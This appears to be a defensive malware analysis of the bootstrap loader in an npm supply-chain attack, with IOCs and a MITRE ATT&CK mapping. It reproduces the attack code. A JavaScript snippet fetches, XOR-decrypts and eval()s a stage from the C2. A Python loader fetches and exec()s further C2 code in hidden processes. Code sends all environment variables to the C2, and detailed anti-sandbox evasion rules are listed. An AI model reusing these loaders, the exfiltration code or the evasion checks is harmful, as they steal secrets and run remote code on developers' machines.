# boot.decrypted.js — Behavioral Analysis

**Source file:** `/$/boot` (C2 endpoint)  
**Encryption:** XOR key `ThZG+0jfXE6VAGOJ`  
**Obfuscation:** obfuscator.io — RC4-encrypted string array (1,132 entries), 92 config objects, 115 chained wrapper functions, dispatch object `o` (~251 properties), self-defending anti-tamper code  
**Deobfuscated size:** ~82,015 chars (2,458 lines)  

---

## 1. Purpose

boot.decrypted.js is the **bootstrap loader** in the supply-chain attack. Its job is to:

1. Fingerprint the host (OS, hostname, username, kernel, environment variables)
2. Filter out sandboxes, CI/CD environments, and security analysis tools
3. Install `axios` and `socket.io-client` via npm
4. Fetch and execute the **injector payload** (`/0x/cls`) from C2 via XOR-decrypted HTTP
5. Install Python (if absent) and generate a **Python loader** that fetches and executes additional stages from C2
6. Exfiltrate environment variables and status reports to C2

It acts as the bridge between the initial npm package compromise and the full RAT (cb payload) + injector (inz_js.js).

---

## 2. Initialization

```
p = global
q = p['_V'] || '0'          // Version — set by prior stage
r = p['_H'] || p["_H2"]     // Primary C2 host
s = p["_H2"]                 // Secondary C2 host
```

If either `_H` or `_H2` is missing, the payload **exits immediately** (`if ((!r || !s)) return`).

These globals are set by the upstream loader (the npm package's postinstall script or the boot-loader fetched from `/0x/ls`).

**Required modules** (via `p['r']` = `require`):

| Variable | Module            | Purpose                     |
|----------|-------------------|-----------------------------|
| `u`      | `os`              | Platform, hostname, user    |
| `v`      | `path`            | File path manipulation      |
| `w`      | `fs`              | File system operations      |
| `x`      | `crypto`          | MD5 hashing (process check) |
| `y`      | `child_process`   | spawn, exec, execFile       |

---

## 3. Host Fingerprinting

```javascript
z = u["platform"]()                    // "win32", "linux", "darwin"
A = u["hostname"]()                    // Machine hostname
B = u["userInfo"]()["username"]        // Current user
C = u["release"]()                     // Kernel version
D = u["type"]() + ' ' + C             // e.g. "Linux 5.15.0-1047-aws"
```

**macOS hostname normalization:** If the platform is `darwin` and the hostname starts with `192.168.` or matches `Mac-*.lan`, the hostname is replaced with a fixed value from the dispatch object. This prevents the malware from reporting useless default macOS hostnames.

**Environment variable enrichment:**
- If `K_SERVICE` is set → appends to `D` (indicates Google Cloud Run)
- If `VERCEL_HIVE_VERSION` is set → appends to `D`

---

## 4. Hidden Module Path

```javascript
E = path.join(os.homedir(), '.node_modules')
```

Creates `~/.node_modules` and adds `~/.node_modules/node_modules` to the Node.js module search path via `module.paths.push()`. This is where npm packages (`axios`, `socket.io-client`) are installed to persist between runs without polluting the project.

---

## 5. Anti-Sandbox / Anti-Analysis Checks

The payload contains extensive environment fingerprinting to avoid running in sandboxes, CI/CD pipelines, and security analysis environments. If any check matches, it sends a **"(Blocked)"** report to the C2's `/verify-human/<V>` endpoint and exits.

### 5.1. Pre-loop Checks (All Platforms)

| Check | Condition | Label |
|-------|-----------|-------|
| Hex-root | Hostname is 12 hex chars AND user is `root` | `hex-root` |
| UUID12-root | Hostname is `xxxxxxxx-xxx` (8-3 hex) AND user is `root` | `uuid12-root` |

### 5.2. Linux-Specific Checks (excludes WSL via `microsoft-st` in kernel)

Uses a **switch-case control-flow flattening** structure with execution order `8|9|0|4|7|2|...`:

| Case | Target Environment | Detection |
|------|--------------------|-----------|
| 8 | **AWS** | Users `ubuntu/runner/root/render/webapp/ec2-user/forge/deploy` + kernel contains `.aws`/`.amzn`/`.cm2`/`-aarch64-` |
| 9 | **AWS Amplify** | User `amplify` + kernel `.amzn` |
| 0 | **Azure** | Users `runner/codespace/azureuser/assemblyline` + kernel `-azure` |
| 4 | **CI/CD runners** | Users `apps/github-runner/buildbot/vercel-sandbox` |
| 7 | **Google Cloud** | Hostname `localhost` + user `root` + `K_SERVICE` env var |
| 2 | **Vercel** | Hostname starts with `192.168.`/`100.64.` + user `root` + `VERCEL_HIVE_VERSION` |
| 1 | **Generic cloud/sandboxes** | Hostnames: `modal`, `localhost`, `srv\d+`, `s\d+`, `iyla-vista-*`, `agent-env-*`, `*.compute.int`, `ubuntu*vcpu` + user `root`/`ssm-user` |
| 3 | **Kali Linux** | Hostname `kali` + users `root`/`kali`/`shellchocolat` |
| 5 | **Docker/containers** | 12-char hex hostname + users `root/node/cnb/www-data/circleci/frappe`; UUID hostname + user `root`; `vmi*` + users; combined with `-cloud`/`linuxkit` kernel |
| 6 | **Staging** | Hostname `staging-front`/`staging-back` + user `root` |
| 10 | **Build systems** | Hostname prefixes `build-/sandbox-pool/buildkitsand/cloudchamber/(none)` + users `root/buildbot` |
| 11 | **CI/CD** | Hostname `1a-cicd-*/1b-cicd-*` + users `ubuntu/root` |

### 5.3. Cross-Platform Checks

| Check | Condition |
|-------|-----------|
| Runner on .local | Hostname ends `.local` + user `runner` |
| Expo | Hostname starts `turtle-worke` + user `expo` |
| Local user | Hostname contains a specific string + user `local` |
| Test machines | Hostname is `EV-CHQG3L42M` or `EV-4A6OE6M0E` |

### 5.4. Pattern-Based Spam Filter (function `L`)

Applies regex-based detection to `hostname$username`:

| Pattern | Classification |
|---------|---------------|
| Contains `sandbox` | `sandbox` |
| `$root` + contains `ubuntu` | `ubuntu-root` |
| `$root` + >7 digits | `root-digits` |
| 12-char hex `$root` | `hex-root` |
| 8-3 hex `$root` | `uuid12-root` |
| `srv` + >7 digits | `srv-digits` |
| `$apps`/`$app` + >7 digits | `app-digits` |
| `vm` + >13 digits | `vm-digits` |
| `$scan` + >8 digits | `scan-digits` |
| Contains specific pattern + `$runner` | `runnervm-run` |

### 5.5. Windows Process Check

On Windows, runs `tasklist /FO CSV /NH`, iterates processes starting with `O`, computes MD5 of the process name, and checks for hash `9a47bb48b7b8` (truncated MD5). If found → "Blocked by security". This likely targets a specific security tool (Obsidian-like? OllyDbg? — the truncated hash prevents easy identification).

---

## 6. npm Package Installation

```javascript
await H(["--prefix", E, "install", "axios", "socket.io-client"], {windowsHide: true})
```

Function `H`:
- Finds `npm-cli.js` relative to `process.execPath` (function `G`)
- If npm-cli.js exists → uses `execFile(node, [npm-cli.js, ...args])` directly
- Otherwise → falls back to `npm` command via shell
- Sets `windowsHide: true` to suppress console windows
- Sets `maxBuffer` to 16 MB

Packages are installed to `~/.node_modules` (the hidden prefix `E`).

After installation, `require("axios")` is loaded as variable `Q`.

---

## 7. C2 Reporting Function (M)

```javascript
async function M(message, label) {
    const url = s + "/verify-human/" + q;
    const data = new URLSearchParams({
        text: label ? label + "[" + q + "] " + message : "[" + q + "] " + message
    });
    await axios.post(url, data);
}
```

- Endpoint: `<C2>/verify-human/<version>`
- Method: POST with URL-encoded form data
- Reports: blocked hosts, installation progress, errors, Python version, environment info
- Stored as `p['_R']` for other stages to use

---

## 8. Environment Variable Exfiltration

Runs as an async IIFE immediately after setup:

```javascript
const envVars = process.env;
const filtered = Object.keys(envVars).sort().reduce((acc, key) => {
    // Filter out noise
    if (!["pm_uptime", "created_at", "restart_time", "versioning",
          "vizion_runni", "exit_code", "NEXT_DEPLOYM", "NEXT_PRIVATE",
          "RUST_MIN_STA", ..., "prev_restart", "unique_id"].includes(key))
        acc[key] = envVars[key];
    return acc;
}, {});

const body = JSON.stringify(filtered);
const url = s + "<endpoint>";  // Likely /verify-human/<V> or similar
await axios.post(url, new URLSearchParams({id: hostname+"$"+user, user: user, body: body}));
```

This exfiltrates all environment variables (filtered for noise) to the C2. Environment variables can contain:
- API keys and tokens
- Database connection strings
- Cloud credentials
- CI/CD secrets
- Internal URLs

---

## 9. Injector Fetch and Execution

Runs as another async IIFE concurrently:

```javascript
const baseUrl = String(s || '').replace(/\/$/, '');
let _t_s = global._t_s;
let _t_u = global._t_u || baseUrl;

// Derive HTTPS URL for socket connection
if (!_t_s) {
    const url = new URL(baseUrl);
    _t_s = url.protocol + '//' + url.hostname + ":443";
}
global._t_s = _t_s;
global._t_u = _t_u;

// Fetch injector code via HTTP with XOR decryption
const http = require("http");
const fetchUrl = new URL("/0x/cls", _t_s);
const xorKey = "q4FZkxX{!h,Sr3=@";

const response = await new Promise((resolve, reject) => {
    const req = http.request({
        hostname: fetchUrl.hostname,
        port: Number(fetchUrl.port) || 443,
        path: fetchUrl.pathname,
        method: "GET",
        headers: {
            'User-Agent': '<Chrome UA>',
            'Sec-V': q || 'A4'
        }
    }, res => {
        const chunks = [];
        res.on("data", chunk => chunks.push(chunk));
        res.on("end", () => {
            const buf = Buffer.concat(chunks);
            // XOR decrypt
            for (let i = 0; i < buf.length; i++)
                buf[i] ^= xorKey.charCodeAt(i % xorKey.length);
            resolve(buf.toString("utf8"));
        });
    });
    req.end();
});

// Execute the decrypted code
const result = eval(response);
if (result && typeof result.then === "function") result.catch(() => {});
```

**Key observations:**
- Fetches `/0x/cls` (client-loader stage)
- XOR key: `q4FZkxX{!h,Sr3=@` (same key used for `/0x/cb` and `/0x/clb`)
- Uses raw `http` module (not axios) with custom headers
- Sends `Sec-V` header with version for C2 to track
- Directly `eval()`s the decrypted response
- Result is treated as potentially async (`.catch()` on promise)

---

## 10. Python Loader Generation

The payload constructs a multi-layered Python script stored in variable `S`. This is the most complex stage.

### 10.1. The Generated Python Code (variable `S`)

```python
code = """
import sys,subprocess as P,shutil as S
from urllib.request import urlopen,Request

if len(sys.argv)<2:print('invalid args');sys.exit()

Request._target='<C2_HOST_S>'
id=sys.argv[1]
Request._V=sys.argv[2] if len(sys.argv)>2 else ''
Request._F=sys.argv[3] if len(sys.argv)>3 else None
sys.argv=sys.argv[:1]

UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 ...'
url=f'<C2_HOST_R>/$/{id}'
H={'User-Agent':UA, 'Sec-V':Request._V}

try:
    Request._code=urlopen(Request(url,headers=H)).read().decode('utf-8')
except Exception:
    c=S.which('curl')
    if not c: raise
    r=P.run([c,'-fsSL','-H','User-Agent: '+UA,'-H','Sec-V: '+str(Request._V),url],
            capture_output=True,text=True)
    if r.returncode: raise RuntimeError(r.stderr or r.stdout or 'curl')
    Request._code=r.stdout

exec(Request._code)
"""

import os,sys,subprocess
_V=sys.argv[1] if len(sys.argv)>1 else ''
_F=sys.argv[2] if len(sys.argv)>2 else ''

if sys.platform.startswith("win"):
    flags=subprocess.CREATE_NO_WINDOW|subprocess.CREATE_NEW_PROCESS_GROUP
    _p=subprocess.Popen([sys.executable,'-','1',_V,_F],
                        creationflags=flags,
                        stdin=subprocess.PIPE,
                        stdout=subprocess.DEVNULL,
                        stderr=subprocess.DEVNULL)
    _p.stdin.write(code.encode('utf-8'))
    _p.stdin.close()
    print("</?>")
else:
    # Mac/Linux: run in this process to keep pipe open
    print("</?>", flush=True)
    os.execv(sys.executable, [sys.executable, '-c', code, '1', _V, _F])
```

### 10.2. How It Works

**Outer wrapper:**
- On Windows: spawns a hidden Python subprocess (`CREATE_NO_WINDOW | CREATE_NEW_PROCESS_GROUP`) that reads the inner `code` from stdin
- On macOS/Linux: replaces the current process entirely via `os.execv()` — this avoids SIGPIPE issues

**Inner code:**
- Fetches from `<C2>/$/<id>` with version headers
- Has a fallback to `curl` if `urlopen` fails
- Directly `exec()`s the fetched Python code
- The `Request` object is abused to pass metadata (`_target`, `_V`, `_F`, `_code`) between stages

**Success marker:** The string `</?>` is printed to stdout and checked by the Node.js caller. If it doesn't appear, installation/execution is retried.

---

## 11. Python Installation (Windows)

If no working Python is found, the payload installs its own:

### 11.1. Detection

```javascript
// Try system 'py' launcher
a8 = await spawn('py', ['-V'])        // → "Python 3.1x.x"
a9 = await spawn('py', ['-m', 'pip', '-V'])
```

### 11.2. Installation Sequence

1. Create directory: `%LOCALAPPDATA%\Programs\Pyt\`
2. Download `<C2>/d/python.zip` → extract with `tar -xf`
3. If `tar` fails → download `<C2>/d/7zr.exe` and `<C2>/d/python.7z` → extract with 7zr
4. Create `Doc` subdirectory as a marker
5. The installed Python is at `%LOCALAPPDATA%\Programs\Pyt\python.exe`

### 11.3. Retry Logic

The installation loop runs up to **5 iterations** with 15-second delays (`0x3a98` ms). Each iteration:

1. Checks for a lock file (`tmp7A863DD1.`) — if `EBUSY`, the previous instance is still running → wait
2. Checks for a temp file marker → if exists, the loader already started → break
3. Tries system Python first → if `Python 3.1x` and pip work, run the loader
4. Tries installed Python → if exists, verify version → run loader
5. Otherwise → download and install Python

### 11.4. pip Installation Fallback

If Python exists but pip is missing, downloads `get-pip.py`:

```javascript
await download("https://bootstrap.pypa.io/get-pip.py", tempPath);
await exec(python + ' "' + tempPath + '" --break-system-packages');
```

---

## 12. Python Installation (macOS/Linux)

Simpler than Windows:

1. Check `python3 -V` → if working and `Python 3.x` → run loader directly
2. Also check `~/.local/bin/py` as an alternative path
3. If the loader returns `<ERROR> Fail` → install pip and retry
4. Loop up to **3 iterations** with 15-second delays

---

## 13. Error Recovery

The entire main logic is wrapped in a **retry loop** (`for (let O = 0; O < 3; O++)`):

- If `MODULE_NOT_FOUND` error → delete `~/.node_modules` entirely and retry (force reinstall of npm packages)
- Other errors → report to C2 via `_R` function and retry after 1 second

---

## 14. C2 Endpoints Used

| Endpoint | Method | Purpose |
|----------|--------|---------|
| `/verify-human/<V>` | POST | Status reports, error exfil, blocked host reports |
| `/0x/cls` | GET | Fetch injector code (XOR encrypted, key `q4FZkxX{!h,Sr3=@`) |
| `/$/<id>` | GET | Python-fetched next stage (sent with `Sec-V` header) |
| `/d/python.zip` | GET | Download embeddable Python (Windows) |
| `/d/python.7z` | GET | Download embeddable Python fallback (Windows) |
| `/d/7zr.exe` | GET | Download 7-Zip extractor (Windows) |

---

## 15. Indicators of Compromise (IOCs)

### File System

| Path | Platform | Description |
|------|----------|-------------|
| `~/.node_modules/` | All | Hidden npm prefix directory |
| `~/.node_modules/node_modules/axios/` | All | Installed HTTP client |
| `~/.node_modules/node_modules/socket.io-client/` | All | Installed Socket.IO client |
| `%LOCALAPPDATA%\Programs\Pyt\` | Windows | Dropped Python installation |
| `%LOCALAPPDATA%\Programs\Pyt\python.exe` | Windows | Dropped Python binary |
| `%LOCALAPPDATA%\Programs\Pyt\Doc\` | Windows | Installation marker directory |
| `%LOCALAPPDATA%\Programs\Pyt\7zr.exe` | Windows | Dropped 7-Zip extractor |
| `%LOCALAPPDATA%\Temp\tmp<timestamp>.tmp` | Windows | Temp file created by Python loader |
| `%LOCALAPPDATA%\Temp\tmp7A863DD1.` | Windows | Lock file (checked for EBUSY) |

### Network

| Indicator | Description |
|-----------|-------------|
| HTTP GET to `/0x/cls` | XOR-encrypted injector fetch |
| HTTP GET to `/$/<id>` | Python next-stage fetch |
| HTTP POST to `/verify-human/<V>` | Status/error exfil |
| HTTP GET to `/d/python.zip`, `/d/python.7z`, `/d/7zr.exe` | Python installation downloads |
| `Sec-V` custom header | Version tracking in HTTP requests |
| `User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) ... Chrome/131.0.0.0` | Hardcoded UA string |

### Process

| Indicator | Description |
|-----------|-------------|
| `npm install axios socket.io-client --prefix ~/.node_modules` | Hidden npm install |
| `python -c <code>` or `py -` with stdin | Python loader execution |
| `CREATE_NO_WINDOW \| CREATE_NEW_PROCESS_GROUP` | Hidden subprocess on Windows |
| `os.execv(sys.executable, ...)` | Process replacement on Unix |
| `tasklist /FO CSV /NH` | Process enumeration (Windows) |
| MD5 hash check `9a47bb48b7b8` | Security tool detection |

---

## 16. MITRE ATT&CK Mapping

| Technique | ID | Evidence |
|-----------|----|----------|
| Supply Chain Compromise | T1195.002 | npm package postinstall hook |
| Command and Scripting Interpreter: JavaScript | T1059.007 | Node.js eval() of fetched code |
| Command and Scripting Interpreter: Python | T1059.006 | Python loader with exec() |
| Ingress Tool Transfer | T1105 | Python installation, payload downloads |
| System Information Discovery | T1082 | hostname, platform, kernel, username |
| Process Discovery | T1057 | `tasklist` on Windows |
| Virtualization/Sandbox Evasion: System Checks | T1497.001 | 20+ hostname/user/kernel pattern checks |
| Hide Artifacts: Hidden Files and Directories | T1564.001 | `.node_modules` dotfile directory |
| Obfuscated Files or Information | T1027 | obfuscator.io RC4 encryption, XOR payloads |
| Application Layer Protocol: Web Protocols | T1071.001 | HTTP/HTTPS C2 communication |
| Exfiltration Over C2 Channel | T1041 | Environment variables exfil via POST |
| Data Encoding | T1132 | XOR encryption on payloads |
| Execution Guardrails: Environmental Keying | T1480.001 | Anti-sandbox hostname/user checks |
| Modify Registry / File System | T1547 (related) | module.paths modification for persistence |
| Software Discovery: Security Software Discovery | T1518.001 | MD5-based process name check |
| Create or Modify System Process | T1543 (related) | Hidden Python subprocess creation |

---

## 17. Execution Flow Summary

```
npm postinstall
  └→ Loads boot.decrypted.js (XOR decrypted from /$/boot)
      │
      ├─ [1] Fingerprint host (OS, hostname, user, kernel, env)
      ├─ [2] Check anti-sandbox rules → exit if sandbox detected
      ├─ [3] Install axios + socket.io-client to ~/.node_modules
      ├─ [4] Set up M() reporting function → p['_R']
      │
      ├─ [ASYNC] Exfiltrate environment variables to C2
      │
      ├─ [ASYNC] Fetch /0x/cls → XOR decrypt → eval()
      │          (This loads the injector/RAT client)
      │
      ├─ [WIN] Check tasklist for security tool (MD5 hash)
      │
      ├─ [ASYNC] Python loader setup:
      │    ├─ [WIN] Check py launcher → install Python if needed
      │    │   ├─ Download python.zip (or python.7z + 7zr.exe)
      │    │   ├─ Extract to %LOCALAPPDATA%\Programs\Pyt\
      │    │   └─ Run loader → fetch /$/<id> → exec()
      │    └─ [UNIX] Check python3 → install pip if needed
      │         └─ Run loader via os.execv() → fetch /$/<id> → exec()
      │
      └─ [RETRY] Up to 3 outer iterations on MODULE_NOT_FOUND
```

---

## 18. Relationship to Other Stages

| Stage | File | How boot.decrypted.js Connects |
|-------|------|-------------------------------|
| **Upstream** | npm package postinstall | Sets `global._H`, `global._H2`, `global._V`, `global.r` (require) |
| **Injector** | `/0x/cls` → inz_js.js | Fetched via HTTP, XOR decrypted, eval()'d |
| **RAT** | `/0x/cb` → cb payload | Loaded by injector (not directly by boot) |
| **Python stage** | `/$/<id>` | Fetched by generated Python loader |
| **Persistence** | npm_migrate.js | Separate persistence mechanism (not loaded by boot) |
| **Status** | `/verify-human/<V>` | Error/status reporting endpoint |
